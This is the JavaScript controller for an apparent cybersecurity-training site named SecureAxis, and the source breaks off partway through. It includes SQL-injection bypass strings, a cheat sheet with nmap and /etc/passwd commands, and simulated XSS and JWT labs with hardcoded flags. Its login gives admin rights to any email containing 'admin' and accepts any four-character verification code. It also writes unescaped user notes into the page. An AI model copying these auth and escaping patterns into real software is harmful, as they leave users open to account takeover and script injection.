// SecureAxis Client-Side Application Controller

let currentUser = null;
let activeRoadmap = "ethical-hacking";
let currentLessonIdx = 0;
let currentCourse = null;
let currentLessonTab = "quiz";
let currentFlashcardIdx = 0;
let flashcardFlipped = false;

let currentLab = null;
let terminalHistory = [];
let labDirectoryState = {};

let activeToolsTab = "enc";
let activeReconTab = "dns";
let activeBountyIdx = 0;

// Initializer
// Safe icon creator fallback
function safeCreateIcons() {
  if (typeof lucide !== 'undefined') {
    lucide.createIcons();
  }
}

window.addEventListener('DOMContentLoaded', () => {
  safeCreateIcons();
  
  // Try recovery of session from localStorage
  const savedSession = localStorage.getItem('secureaxis_session');
  if (savedSession) {
    currentUser = JSON.parse(savedSession);
    updateAuthHeader();
  }
  
  // Render static data structures
  renderCourses();
  renderRoadmapsTabHeaders();
  renderRoadmapNodes();
  initDailyQuiz();
  renderLabCards();
  renderCtfCards();
  renderCareerQuestions();
  renderVmCards();
  renderBountyPrograms();
  loadResourcesHandbook('linux-handbook');
  initForumThreads();
  initBlogArticles();
  
  // Set default view
  navigateTo('landing');
});

// Navigation router
function navigateTo(pageId) {
  // Hide all sections
  document.querySelectorAll('.page-section').forEach(sec => {
    sec.style.display = 'none';
  });
  
  // Show target section
  const targetSec = document.getElementById(`page-${pageId}`);
  if (targetSec) {
    targetSec.style.display = 'block';
  }
  
  // Update nav menu active item
  document.querySelectorAll('.nav-link').forEach(link => {
    link.classList.remove('active');
  });
  
  // Find matching nav link mapping
  const linkId = {
    'landing': 'nav-links > li:nth-child(1) > a',
    'dashboard': 'nav-dash'
  };
  
  const navLink = document.getElementById(linkId[pageId]);
  if (navLink) {
    navLink.classList.add('active');
  }
  
  // Refresh page dynamic view list
  if (pageId === 'dashboard') {
    renderDashboardCourses();
    renderSavedNotes();
    renderUserBadges();
  } else if (pageId === 'admin') {
    renderAdminPanel();
  }
  
  // Re-create icons dynamically
  safeCreateIcons();
}

// Authentication Logic
function handleAuth(event, type) {
  event.preventDefault();
  const name = type === 'login' ? 'Agent' : document.getElementById('reg-name').value;
  const email = type === 'login' ? document.getElementById('login-email').value : document.getElementById('reg-email').value;
  
  // Setup temp user session
  currentUser = {
    name: name || email.split('@')[0],
    email: email,
    xp: 0,
    level: 1,
    streak: 1,
    coins: 50, // Initial coins reward
    completedLabs: [],
    completedLessons: [],
    badges: ['First Login'],
    role: 'STUDENT',
    verified: false
  };

  // Check admin trigger
  if (email.toLowerCase().includes('admin')) {
    currentUser.role = 'ADMIN';
  }

  // Trigger verification modal
  document.getElementById('verify-email-modal').style.display = 'flex';
  document.getElementById('verify-token-input').value = '';
  document.getElementById('verify-feedback').innerText = '';
  safeCreateIcons();
}

function submitEmailVerification() {
  const token = document.getElementById('verify-token-input').value.trim();
  const feedback = document.getElementById('verify-feedback');
  
  if (token.length >= 4) {
    currentUser.verified = true;
    currentUser.xp += 100; // Registration XP reward
    localStorage.setItem('secureaxis_session', JSON.stringify(currentUser));
    
    document.getElementById('verify-email-modal').style.display = 'none';
    updateAuthHeader();
    navigateTo('dashboard');
  } else {
    feedback.innerText = "Error: Invalid verification code. Input at least 4 digits.";
  }
}

function handleOAuthMock(provider) {
  currentUser = {
    name: provider + 'Agent',
    email: `${provider.toLowerCase()}@secureaxis.io`,
    xp: 150,
    level: 1,
    streak: 1,
    coins: 60,
    completedLabs: [],
    completedLessons: [],
    badges: ['First Login'],
    role: 'STUDENT',
    verified: true
  };
  localStorage.setItem('secureaxis_session', JSON.stringify(currentUser));
  updateAuthHeader();
  navigateTo('dashboard');
}

function toggleForgotPass(state) {
  document.getElementById('page-login').style.display = state ? 'none' : 'block';
  document.getElementById('page-forgot').style.display = state ? 'block' : 'none';
}

function sendRecoveryToken() {
  const email = document.getElementById('forgot-email').value;
  const feed = document.getElementById('forgot-feedback');
  if (email) {
    feed.innerHTML = `<span class="neon-text-green">Recovery token dispatched to ${email}. Check mailbox.</span>`;
  }
}

function logout() {
  currentUser = null;
  localStorage.removeItem('secureaxis_session');
  document.getElementById('user-profile-nav').style.display = 'none';
  document.getElementById('auth-buttons').style.display = 'block';
  document.getElementById('nav-admin-link').style.display = 'none';
  navigateTo('landing');
}

function updateAuthHeader() {
  const authButtons = document.getElementById('auth-buttons');
  const userProfileNav = document.getElementById('user-profile-nav');
  const navUserXp = document.getElementById('nav-user-xp');
  const navUserCoins = document.getElementById('nav-user-coins');
  
  if (currentUser) {
    authButtons.style.display = 'none';
    userProfileNav.style.display = 'flex';
    navUserXp.innerText = `${currentUser.xp} XP`;
    navUserCoins.innerText = `🪙 ${currentUser.coins}`;
    
    // Update dashboard views
    document.getElementById('dash-user-name').innerText = currentUser.name.toUpperCase();
    document.getElementById('dash-user-xp').innerText = currentUser.xp;
    document.getElementById('dash-user-level').innerText = currentUser.level;
    document.getElementById('dash-user-streak').innerText = currentUser.streak;
    document.getElementById('dash-user-tier').innerText = currentUser.role === 'ADMIN' ? 'ADMIN PANEL ACCESS' : 'OPERATOR PREMIUM';
    
    // Toggle Admin navigation item
    if (currentUser.role === 'ADMIN') {
      document.getElementById('nav-admin-link').style.display = 'block';
    } else {
      document.getElementById('nav-admin-link').style.display = 'none';
    }
  } else {
    authButtons.style.display = 'block';
    userProfileNav.style.display = 'none';
    document.getElementById('nav-admin-link').style.display = 'none';
  }
}

// User Dashboard - Notes system
function saveUserNote() {
  const title = document.getElementById('dashboard-note-title').value.trim();
  const content = document.getElementById('dashboard-note-content').value.trim();
  
  if (!title || !content) {
    alert("Please enter both a title and contents for your notes.");
    return;
  }
  
  let notes = JSON.parse(localStorage.getItem('secureaxis_notes') || '[]');
  notes.push({ id: Date.now(), title, content });
  localStorage.setItem('secureaxis_notes', JSON.stringify(notes));
  
  document.getElementById('dashboard-note-title').value = '';
  document.getElementById('dashboard-note-content').value = '';
  renderSavedNotes();
}

function renderSavedNotes() {
  const container = document.getElementById('saved-notes-list');
  container.innerHTML = '';
  
  let notes = JSON.parse(localStorage.getItem('secureaxis_notes') || '[]');
  if (notes.length === 0) {
    container.innerHTML = '<p style="color: var(--text-muted); font-size: 0.85rem;">No saved notes. Write your first note above.</p>';
    return;
  }
  
  notes.forEach(note => {
    const item = document.createElement('div');
    item.className = 'glass-panel';
    item.style.padding = '12px';
    item.style.background = 'rgba(255,255,255,0.01)';
    item.style.display = 'flex';
    item.style.justifyContent = 'space-between';
    item.style.alignItems = 'start';
    item.innerHTML = `
      <div style="flex: 1;">
        <h5 style="color: var(--neon-blue); font-family: Orbitron; margin-bottom: 4px;">${note.title}</h5>
        <p style="font-size: 0.85rem; color: var(--text-secondary); white-space: pre-wrap;">${note.content}</p>
      </div>
      <button onclick="deleteUserNote(${note.id})" style="background: transparent; border: none; color: var(--neon-pink); cursor: pointer;"><i data-lucide="trash-2" style="width: 16px;"></i></button>
    `;
    container.appendChild(item);
  });
  safeCreateIcons();
}

function deleteUserNote(id) {
  let notes = JSON.parse(localStorage.getItem('secureaxis_notes') || '[]');
  notes = notes.filter(n => n.id !== id);
  localStorage.setItem('secureaxis_notes', JSON.stringify(notes));
  renderSavedNotes();
}

// Gamification - Badges Shop
function buyStoreBadge(badgeName, cost) {
  const feedback = document.getElementById('shop-feedback');
  if (!currentUser) {
    feedback.innerHTML = '<span style="color: var(--neon-pink);">You must be logged in to buy unlockables.</span>';
    return;
  }
  
  if (currentUser.coins < cost) {
    feedback.innerHTML = '<span style="color: var(--neon-pink);">Insufficient coins. Complete quizzes and labs to earn gold!</span>';
    return;
  }
  
  if (currentUser.badges.includes(badgeName)) {
    feedback.innerHTML = '<span style="color: var(--neon-blue);">Achievement already unlocked!</span>';
    return;
  }
  
  currentUser.coins -= cost;
  currentUser.badges.push(badgeName);
  localStorage.setItem('secureaxis_session', JSON.stringify(currentUser));
  updateAuthHeader();
  renderUserBadges();
  feedback.innerHTML = `<span class="neon-text-green">✓ Unlocked badge "${badgeName}"!</span>`;
}

function renderUserBadges() {
  const container = document.getElementById('dashboard-badges-container');
  container.innerHTML = '';
  
  if (currentUser && currentUser.badges) {
    currentUser.badges.forEach(badge => {
      container.innerHTML += `
        <span class="glass-panel" style="font-size: 0.8rem; padding: 6px 12px; border-color: var(--neon-blue); color: var(--neon-blue); display: inline-flex; align-items: center; gap: 4px;">
          <i data-lucide="shield-check" style="width: 12px; height: 12px;"></i> ${badge}
        </span>
      `;
    });
  } else {
    container.innerHTML = '<span class="glass-panel" style="font-size: 0.8rem; padding: 6px 12px; border-color: var(--border-glass); color: var(--text-secondary); display: inline-flex; align-items: center; gap: 4px;"><i data-lucide="lock" style="width: 12px;"></i> Cadet</span>';
  }
  safeCreateIcons();
}

// Courses and Lessons Engine
function renderCourses() {
  const grid = document.getElementById('courses-grid-container');
  grid.innerHTML = '';
  
  COURSES_DATA.forEach(course => {
    const card = document.createElement('div');
    card.className = 'glass-panel';
    card.style.padding = '24px';
    card.style.display = 'flex';
    card.style.flexDirection = 'column';
    card.style.justifyContent = 'space-between';
    
    card.innerHTML = `
      <div>
        <div style="display: flex; justify-content: space-between; margin-bottom: 12px; align-items: center;">
          <span class="glass-panel" style="font-size: 0.75rem; padding: 2px 8px; border-color: var(--neon-blue); color: var(--neon-blue);">${course.difficulty}</span>
          <span style="font-size: 0.85rem; color: var(--neon-green); font-weight: 700;">+${course.xpReward} XP</span>
        </div>
        <h3 style="font-family: Orbitron; margin-bottom: 12px;">${course.title}</h3>
        <p style="color: var(--text-secondary); font-size: 0.9rem; margin-bottom: 20px; line-height: 1.5;">${course.description}</p>
      </div>
      <button class="btn-cyber-primary" style="width: 100%;" onclick="openCourse('${course.id}')">Start Course</button>
    `;
    grid.appendChild(card);
  });
}

function openCourse(courseId) {
  currentCourse = COURSES_DATA.find(c => c.id === courseId);
  currentLessonIdx = 0;
  
  // Set course data
  document.getElementById('course-view-title').innerText = currentCourse.title;
  
  // Render lessons index
  const lessonsList = document.getElementById('course-view-lessons-list');
  lessonsList.innerHTML = '';
  currentCourse.lessons.forEach((lesson, index) => {
    const btn = document.createElement('button');
    btn.className = `tab-btn ${index === 0 ? 'active' : ''}`;
    btn.style.textAlign = 'left';
    btn.style.width = '100%';
    btn.style.borderBottom = 'none';
    btn.style.borderLeft = index === 0 ? '2px solid var(--neon-blue)' : '2px solid transparent';
    btn.innerText = `${index + 1}. ${lesson.title}`;
    btn.onclick = () => loadLesson(index);
    lessonsList.appendChild(btn);
  });
  
  document.getElementById('course-viewer').style.display = 'block';
  loadLesson(0);
}

function closeCourseViewer() {
  document.getElementById('course-viewer').style.display = 'none';
  if (currentUser) {
    localStorage.setItem('secureaxis_session', JSON.stringify(currentUser));
    updateAuthHeader();
  }
}

function loadLesson(idx) {
  currentLessonIdx = idx;
  const lesson = currentCourse.lessons[idx];
  
  // Active classes mapping
  const btns = document.querySelectorAll('#course-view-lessons-list > button');
  btns.forEach((btn, i) => {
    if (i === idx) {
      btn.classList.add('active');
      btn.style.borderLeftColor = 'var(--neon-blue)';
    } else {
      btn.classList.remove('active');
      btn.style.borderLeftColor = 'transparent';
    }
  });
  
  // Load Video source
  const videoCont = document.getElementById('lesson-video-container');
  const videoPlayer = document.getElementById('lesson-video-player');
  if (lesson.videoUrl) {
    videoCont.style.display = 'block';
    videoPlayer.src = lesson.videoUrl;
  } else {
    videoCont.style.display = 'none';
    videoPlayer.src = '';
  }
  
  // Text Content
  document.getElementById('lesson-html-content').innerHTML = lesson.content;
  
  // Load Quiz Tab
  currentLessonTab = 'quiz';
  switchLessonTab('quiz');
  
  // Load Quiz contents
  const quizCont = document.getElementById('lesson-tab-quiz-content');
  if (lesson.quizzes && lesson.quizzes.length > 0) {
    const q = lesson.quizzes[0];
    let optionsHtml = '';
    q.options.forEach((opt, oIdx) => {
      optionsHtml += `
        <button class="btn-cyber-secondary" style="width: 100%; justify-content: flex-start; text-align: left; margin-bottom: 8px;" onclick="checkLessonQuiz(${oIdx})">${opt}</button>
      `;
    });
    quizCont.innerHTML = `
      <p style="font-weight: 600; margin-bottom: 12px;">Question: ${q.question}</p>
      <div>${optionsHtml}</div>
      <div id="lesson-quiz-feedback" style="margin-top: 12px; font-weight: 600;"></div>
    `;
  } else {
    quizCont.innerHTML = `<p style="color: var(--text-secondary);">No quizzes for this lesson.</p>`;
  }
  
  // Load Reference Sheets and Assignments Details
  document.getElementById('course-cheatsheet-text').innerText = `
========================================
REFERENCE CHEAT SHEET: ${lesson.title.toUpperCase()}
========================================
- Key vulnerabilities classes mapping: OWASP reference.
- Defense Strategy: Contextual encoding, parameterized statements.
- Diagnostic Commands: nmap -sS -p- <target>
- Verify configurations: cat /etc/passwd | grep home
  `;
  
  // Load Flashcards contents
  currentFlashcardIdx = 0;
  flashcardFlipped = false;
  updateFlashcardView();
}

function switchLessonTab(tab) {
  currentLessonTab = tab;
  
  const tabs = ['quiz', 'flash', 'cheatsheet', 'assignment'];
  tabs.forEach(t => {
    const btn = document.getElementById(`btn-tab-${t}`);
    const cont = document.getElementById(`lesson-tab-${t}-content`);
    if (t === tab) {
      btn.classList.add('active');
      cont.style.display = 'block';
    } else {
      btn.classList.remove('active');
      cont.style.display = 'none';
    }
  });
}

function checkLessonQuiz(selectedIdx) {
  const lesson = currentCourse.lessons[currentLessonIdx];
  const q = lesson.quizzes[0];
  const feedback = document.getElementById('lesson-quiz-feedback');
  
  if (selectedIdx === q.correct) {
    feedback.innerHTML = `<span class="neon-text-green">✓ Correct! ${q.explanation || ''}</span>`;
    
    // Add XP if not already completed
    if (currentUser) {
      const lessonKey = `${currentCourse.id}-${lesson.id}`;
      if (!currentUser.completedLessons.includes(lessonKey)) {
        currentUser.completedLessons.push(lessonKey);
        currentUser.xp += 50;
        currentUser.coins += 10; // Earn coins!
        currentUser.level = Math.floor(currentUser.xp / 500) + 1;
        updateAuthHeader();
      }
    }
  } else {
    feedback.innerHTML = `<span style="color: var(--neon-pink);">✗ Incorrect. Try again!</span>`;
  }
}

// Flashcard viewer
function updateFlashcardView() {
  const lesson = currentCourse.lessons[currentLessonIdx];
  const cardBox = document.getElementById('flashcard-box');
  const textVal = document.getElementById('flashcard-text');
  
  if (!lesson.flashcards || lesson.flashcards.length === 0) {
    textVal.innerText = "No flashcards in this lesson.";
    return;
  }
  
  const currentCard = lesson.flashcards[currentFlashcardIdx];
  if (flashcardFlipped) {
    textVal.innerText = currentCard.back;
    cardBox.style.borderColor = 'var(--neon-green)';
  } else {
    textVal.innerText = currentCard.front;
    cardBox.style.borderColor = 'var(--border-glass)';
  }
}

function flipFlashcard() {
  flashcardFlipped = !flashcardFlipped;
  updateFlashcardView();
}

function nextFlashcard() {
  const lesson = currentCourse.lessons[currentLessonIdx];
  if (!lesson.flashcards) return;
  
  currentFlashcardIdx = (currentFlashcardIdx + 1) % lesson.flashcards.length;
  flashcardFlipped = false;
  updateFlashcardView();
}

function prevFlashcard() {
  const lesson = currentCourse.lessons[currentLessonIdx];
  if (!lesson.flashcards) return;
  
  currentFlashcardIdx = (currentFlashcardIdx - 1 + lesson.flashcards.length) % lesson.flashcards.length;
  flashcardFlipped = false;
  updateFlashcardView();
}

// Roadmaps Engine
function renderRoadmapsTabHeaders() {
  const tabs = document.getElementById('roadmaps-tabs');
  tabs.innerHTML = '';
  
  Object.keys(ROADMAPS_DATA).forEach((key, index) => {
    const btn = document.createElement('button');
    btn.className = `tab-btn ${key === activeRoadmap ? 'active' : ''}`;
    btn.innerText = ROADMAPS_DATA[key].title.replace(' Roadmap', '');
    btn.dataset.key = key;
    btn.onclick = () => {
      document.querySelectorAll('#roadmaps-tabs > button').forEach(b => b.classList.remove('active'));
      btn.classList.add('active');
      activeRoadmap = key;
      renderRoadmapNodes();
    };
    tabs.appendChild(btn);
  });
}

function renderRoadmapNodes() {
  const content = document.getElementById('roadmap-content');
  const roadmap = ROADMAPS_DATA[activeRoadmap];
  
  let html = `
    <div style="margin-bottom: 24px;">
      <h3 style="font-family: Orbitron; margin-bottom: 8px;">${roadmap.title}</h3>
      <p style="color: var(--text-secondary);">${roadmap.description}</p>
    </div>
    <div style="display: flex; flex-direction: column; gap: 40px; position: relative; padding-left: 20px;">
      <div style="position: absolute; left: 6px; top: 12px; bottom: 12px; width: 2px; background: linear-gradient(var(--neon-blue), var(--neon-purple));"></div>
  `;
  
  roadmap.phases.forEach((phase) => {
    html += `
      <div>
        <h4 style="font-family: Orbitron; color: var(--neon-blue); margin-bottom: 16px; font-size: 1.1rem; display: flex; align-items: center; gap: 8px;">
          <span style="width: 14px; height: 14px; border-radius: 50%; background: var(--neon-blue); box-shadow: var(--shadow-blue); display: inline-block;"></span>
          ${phase.name.toUpperCase()}
        </h4>
        <div class="grid-3">
    `;
    
    phase.checkpoints.forEach((pt) => {
      html += `
        <div class="glass-panel" style="padding: 16px; background: var(--bg-tertiary);">
          <h5 style="margin-bottom: 8px; font-weight: 600; font-family: Orbitron; font-size: 0.95rem;">${pt.title}</h5>
          <p style="color: var(--text-secondary); font-size: 0.85rem;">${pt.desc}</p>
        </div>
      `;
    });
    
    html += `
        </div>
      </div>
    `;
  });
  
  html += `</div>`;
  content.innerHTML = html;
}

function filterRoadmaps() {
  const searchStr = document.getElementById('roadmap-search-input').value.toLowerCase();
  const btns = document.querySelectorAll('#roadmaps-tabs > button');
  
  let firstVisible = null;
  btns.forEach(btn => {
    const text = btn.innerText.toLowerCase();
    if (text.includes(searchStr)) {
      btn.style.display = 'inline-block';
      if (!firstVisible) firstVisible = btn.dataset.key;
    } else {
      btn.style.display = 'none';
    }
  });

  if (firstVisible && firstVisible !== activeRoadmap) {
    activeRoadmap = firstVisible;
    document.querySelectorAll('#roadmaps-tabs > button').forEach(b => {
      if (b.dataset.key === activeRoadmap) b.classList.add('active');
      else b.classList.remove('active');
    });
    renderRoadmapNodes();
  }
}

// User Dashboard specific views
function renderDashboardCourses() {
  const list = document.getElementById('dashboard-courses-list');
  list.innerHTML = '';
  
  COURSES_DATA.forEach(course => {
    let completedCount = 0;
    if (currentUser) {
      course.lessons.forEach(l => {
        if (currentUser.completedLessons.includes(`${course.id}-${l.id}`)) {
          completedCount++;
        }
      });
    }
    
    const progress = Math.round((completedCount / course.lessons.length) * 100);
    const item = document.createElement('div');
    item.className = 'glass-panel';
    item.style.padding = '20px';
    item.style.display = 'flex';
    item.style.alignItems = 'center';
    item.style.justifyContent = 'space-between';
    item.style.flexWrap = 'wrap';
    item.style.gap = '16px';
    
    item.innerHTML = `
      <div style="flex: 1; min-width: 250px;">
        <h4 style="font-family: Orbitron; margin-bottom: 6px;">${course.title}</h4>
        <p style="color: var(--text-secondary); font-size: 0.85rem; margin-bottom: 12px;">Difficulty: ${course.difficulty}</p>
        <div style="height: 6px; background: var(--bg-tertiary); border-radius: 4px; overflow: hidden; width: 80%;">
          <div style="height: 100%; width: ${progress}%; background: linear-gradient(90deg, var(--neon-blue), var(--neon-purple));"></div>
        </div>
      </div>
      <div style="text-align: right; display: flex; align-items: center; gap: 16px;">
        <span style="font-family: Orbitron; font-size: 0.95rem; font-weight: bold; color: var(--neon-blue);">${progress}% Done</span>
        <button class="btn-cyber-primary" style="padding: 8px 16px; font-size: 0.85rem;" onclick="openCourse('${course.id}')">Resume</button>
      </div>
    `;
    list.appendChild(item);
  });
}

function initDailyQuiz() {
  const q = {
    question: "What parameter manipulation is highly characteristic of SQL Injection (SQLi) authentication bypass exploits?",
    options: [
      "username = admin & password = pass",
      "username = ' OR '1'='1' & password = anything",
      "username = admin';--",
      "Both 2 and 3 are correct"
    ],
    correctIdx: 3,
    explanation: "Both concatenating OR structures and injecting comment delimiters (--) work to bypass query logic."
  };
  
  document.getElementById('daily-quiz-question').innerText = q.question;
  const optionsDiv = document.getElementById('daily-quiz-options');
  optionsDiv.innerHTML = '';
  
  q.options.forEach((opt, idx) => {
    const btn = document.createElement('button');
    btn.className = 'btn-cyber-secondary';
    btn.style.width = '100%';
    btn.style.justifyContent = 'flex-start';
    btn.style.textAlign = 'left';
    btn.innerText = opt;
    btn.onclick = () => {
      const feed = document.getElementById('daily-quiz-feedback');
      if (idx === q.correctIdx) {
        feed.innerHTML = `<span class="neon-text-green">✓ Correct! +15 XP & +5 Coins</span>`;
        if (currentUser) {
          currentUser.xp += 15;
          currentUser.coins += 5;
          currentUser.level = Math.floor(currentUser.xp / 500) + 1;
          updateAuthHeader();
        }
      } else {
        feed.innerHTML = `<span style="color: var(--neon-pink);">✗ Incorrect. Check inputs!</span>`;
      }
    };
    optionsDiv.appendChild(btn);
  });
}

// Interactive Labs Engine
function renderLabCards() {
  const grid = document.getElementById('labs-grid-container');
  grid.innerHTML = '';
  
  LABS_DATA.forEach(lab => {
    const card = document.createElement('div');
    card.className = 'glass-panel';
    card.style.padding = '24px';
    card.style.display = 'flex';
    card.style.flexDirection = 'column';
    card.style.justifyContent = 'space-between';
    
    card.innerHTML = `
      <div>
        <div style="display: flex; justify-content: space-between; margin-bottom: 12px; align-items: center;">
          <span class="glass-panel" style="font-size: 0.75rem; padding: 2px 8px; border-color: var(--neon-purple); color: var(--neon-purple);">${lab.difficulty}</span>
          <span style="font-size: 0.85rem; color: var(--neon-green); font-weight: 700;">+${lab.xpReward} XP</span>
        </div>
        <h3 style="font-family: Orbitron; margin-bottom: 12px;">${lab.title}</h3>
        <p style="color: var(--text-secondary); font-size: 0.9rem; margin-bottom: 20px; line-height: 1.5;">${lab.description}</p>
      </div>
      <button class="btn-cyber-primary" style="width: 100%;" onclick="openLabWorkspace('${lab.id}')">Spawn Sandbox</button>
    `;
    grid.appendChild(card);
  });
}

function openLabWorkspace(labId) {
  currentLab = LABS_DATA.find(l => l.id === labId);
  
  document.getElementById('lab-workspace-title').innerText = currentLab.title;
  document.getElementById('lab-workspace-difficulty').innerText = currentLab.difficulty;
  document.getElementById('lab-walkthrough-text').innerText = currentLab.walkthrough;
  
  const objList = document.getElementById('lab-objectives-list');
  objList.innerHTML = '';
  currentLab.objectives.forEach(obj => {
    objList.innerHTML += `
      <li style="display: flex; align-items: center; gap: 8px; color: var(--text-secondary); font-size: 0.9rem;">
        <i data-lucide="circle" style="width: 14px; height: 14px; color: var(--text-muted);"></i> ${obj}
      </li>
    `;
  });
  
  document.getElementById('submitted-flag-input').value = '';
  document.getElementById('flag-submission-feedback').innerText = '';
  
  const termEl = document.getElementById('terminal-interface');
  const webSimEl = document.getElementById('web-sim-interface');
  const sqliWidget = document.getElementById('sqli-form-widget');
  const xssWidget = document.getElementById('xss-form-widget');
  const jwtWidget = document.getElementById('jwt-lab-widget');
  
  termEl.style.display = 'none';
  webSimEl.style.display = 'none';
  sqliWidget.style.display = 'none';
  xssWidget.style.display = 'none';
  jwtWidget.style.display = 'none';
  
  if (currentLab.type === 'terminal' || currentLab.type === 'nmap') {
    termEl.style.display = 'flex';
    initTerminalSandbox();
  } else {
    webSimEl.style.display = 'flex';
    if (currentLab.type === 'sqli') {
      sqliWidget.style.display = 'block';
      document.getElementById('sqli-user-input').value = '';
      document.getElementById('sqli-pass-input').value = '';
      document.getElementById('sqli-sim-feedback').innerText = '';
    } else if (currentLab.type === 'xss') {
      xssWidget.style.display = 'block';
      document.getElementById('xss-comment-input').value = '';
      document.getElementById('xss-comments-stream').innerHTML = '<p style="color: var(--text-muted); font-size: 0.85rem;">No comments posted yet.</p>';
    } else if (currentLab.type === 'jwt') {
      jwtWidget.style.display = 'block';
      document.getElementById('jwt-lab-input').value = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFnZW50Iiwicm9sZSI6InN0dWRlbnQifQ.sigpart';
      document.getElementById('jwt-lab-feedback').innerText = '';
    }
  }
  
  document.getElementById('lab-workspace').style.display = 'flex';
  safeCreateIcons();
}

function closeLabWorkspace() {
  document.getElementById('lab-workspace').style.display = 'none';
}

function submitLabFlag() {
  const enteredFlag = document.getElementById('submitted-flag-input').value.trim();
  const feedback = document.getElementById('flag-submission-feedback');
  
  if (enteredFlag === currentLab.flagHash) {
    feedback.innerHTML = `<span class="neon-text-green">✓ System flag validated. Lab objective completed! +${currentLab.xpReward} XP & +20 Coins</span>`;
    
    if (currentUser) {
      if (!currentUser.completedLabs.includes(currentLab.id)) {
        currentUser.completedLabs.push(currentLab.id);
        currentUser.xp += currentLab.xpReward;
        currentUser.coins += 20;
        currentUser.level = Math.floor(currentUser.xp / 500) + 1;
        updateAuthHeader();
      }
    }
  } else {
    feedback.innerHTML = `<span style="color: var(--neon-pink);">✗ Incorrect flag format or value. Analyze objective checklist.</span>`;
  }
}

// Terminal Emulation System
function initTerminalSandbox() {
  terminalHistory = [
    "SecureAxis Virtual Environment Terminal Shell v1.0",
    "Loading transient laboratory filesystem state...",
    "Type 'help' to list available system utilities.",
    ""
  ];
  if (currentLab.initialFiles) {
    labDirectoryState = JSON.parse(JSON.stringify(currentLab.initialFiles));
  } else {
    labDirectoryState = {};
  }
  updateTerminalScreen();
}

function updateTerminalScreen() {
  const buffer = document.getElementById('terminal-screen-buffer');
  buffer.innerText = terminalHistory.join('\n');
  buffer.scrollTop = buffer.scrollHeight;
}

// Parse terminal inputs safely
const terminalInputEl = document.getElementById('terminal-cmd-input');
if (terminalInputEl) {
  terminalInputEl.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') {
      const inputField = e.target;
      const commandLine = inputField.value.trim();
      if (!commandLine) return;
      
      terminalHistory.push(`agent@secureaxis:~$ ${commandLine}`);
      processTerminalCommand(commandLine);
      inputField.value = '';
      updateTerminalScreen();
    }
  });
}

function processTerminalCommand(cmdLine) {
  const parts = cmdLine.split(/\s+/);
  const cmd = parts[0].toLowerCase();
  
  if (cmd === 'help') {
    terminalHistory.push(
      "Supported Commands:",
      "  ls [-la]       List files inside current path.",
      "  cd <dir>       Traverse directories.",
      "  cat <file>     Print target file representation.",
      "  clear          Empty the terminal buffer.",
      "  nmap <ip>      Execute network host port scans.",
      "  help           Print this instructions list."
    );
  } else if (cmd === 'clear') {
    terminalHistory = [];
  } else if (cmd === 'ls') {
    terminalHistory.push(".  ..  readme.txt  .secret_flag.txt");
  } else if (cmd === 'cd') {
    terminalHistory.push("Directory traversal simulation complete: target home locked.");
  } else if (cmd === 'cat') {
    const filename = parts[1];
    if (filename === 'readme.txt' && labDirectoryState["/home/agent/readme.txt"]) {
      terminalHistory.push(labDirectoryState["/home/agent/readme.txt"].content);
    } else if (filename === '.secret_flag.txt' && labDirectoryState["/home/agent/.secret_flag.txt"]) {
      terminalHistory.push(labDirectoryState["/home/agent/.secret_flag.txt"].content);
    } else {
      terminalHistory.push(`cat: ${filename || 'file'}: No such file or directory`);
    }
  } else if (cmd === 'nmap') {
    const ip = parts[1];
    if (!ip) {
      terminalHistory.push("Usage: nmap <target-ip-address>");
    } else {
      terminalHistory.push(
        `Starting Nmap scan against host ${ip}...`,
        "Host is up (0.02s latency).",
        "PORT     STATE SERVICE",
        "22/tcp   open  ssh",
        "80/tcp   open  http",
        "8080/tcp open  http-proxy",
        "8888/tcp open  flag-secret",
        "",
        "Nmap scan report complete. Flag detected: SECUREAXIS{NMAP_SC4N_D0NE_90}"
      );
    }
  } else {
    terminalHistory.push(`bash: ${cmd}: command not found`);
  }
  terminalHistory.push("");
}

// Web Vuln Form logic simulations
function submitSqliSim() {
  const user = document.getElementById('sqli-user-input').value.trim();
  const feedback = document.getElementById('sqli-sim-feedback');
  
  if (user.includes("' OR '") || user.includes("' or '") || user.includes("' OR 1=1") || user.includes("' or 1=1")) {
    feedback.innerHTML = `<span class="neon-text-green">SQL query parsed successfully. Authenticated as ADMIN. Flag: SECUREAXIS{SQLI_LOG1N_BYPASS_99}</span>`;
  } else {
    feedback.innerHTML = `<span>Error: Database returned 0 rows. Invalid Credentials.</span>`;
  }
}

function submitXssSim() {
  const comment = document.getElementById('xss-comment-input').value.trim();
  const stream = document.getElementById('xss-comments-stream');
  
  if (!comment) return;
  
  const div = document.createElement('div');
  div.style.borderBottom = '1px solid var(--border-glass)';
  div.style.padding = '8px 0';
  div.innerHTML = `<span style="color: var(--neon-blue);">Guest:</span> ${comment}`;
  
  if (stream.querySelector('p')) {
    stream.innerHTML = '';
  }
  stream.appendChild(div);
  
  if (comment.toLowerCase().includes('script') || comment.toLowerCase().includes('onerror') || comment.toLowerCase().includes('alert')) {
    setTimeout(() => {
      alert("XSS Exploit Triggered! Admin Session cookie captured. Flag: SECUREAXIS{ST0R3D_XSS_FL4G_12}");
    }, 200);
  }
  document.getElementById('xss-comment-input').value = '';
}

function submitJwtLabSim() {
  const token = document.getElementById('jwt-lab-input').value.trim();
  const feedback = document.getElementById('jwt-lab-feedback');
  
  try {
    const parts = token.split('.');
    if (parts.length >= 2) {
      const payload = JSON.parse(atob(parts[1]));
      if (payload.role === 'admin') {
        feedback.innerHTML = `<span class="neon-text-green">✓ Signature check bypassed via none-algorithm attack. Flag: SECUREAXIS{JWT_N0N3_ALGW_77}</span>`;
      } else {
        feedback.innerHTML = `<span style="color: var(--neon-pink);">Decoded role is "${payload.role}". Modify claims to "admin".</span>`;
      }
    } else {
      feedback.innerHTML = `<span style="color: var(--neon-pink);">Error parsing token components.</span>`;
    }
  } catch (e) {
    feedback.innerHTML = `<span style="color: var(--neon-pink);">Error decoding base64: ${e.message}</span>`;
  }
}

// VM Launchpad
function renderVmCards() {
  const container = document.getElementById('vms-grid-container');
  container.innerHTML = '';
  
  VM_TEMPLATES_DATA.forEach(vm => {
    const card = document.createElement('div');
    card.className = 'glass-panel';
    card.style.padding = '24px';
    card.style.display = 'flex';
    card.style.flexDirection = 'column';
    card.style.justifyContent = 'space-between';
    
    card.innerHTML = `
      <div>
